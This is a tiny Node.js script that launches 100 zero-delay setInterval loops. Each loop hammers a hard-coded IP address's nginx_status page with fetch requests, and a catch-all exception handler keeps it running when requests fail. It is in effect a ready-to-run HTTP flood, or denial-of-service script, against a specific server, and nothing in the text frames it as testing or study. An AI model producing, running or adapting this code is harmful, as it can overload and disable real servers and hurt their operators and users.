process.on('uncaughtException', (e) => {
console.log(e);
});

for (let i = 0; i < 100; i++) {
setInterval(() => {
fetch('http://50.7.233.50/nginx_status');
});
}
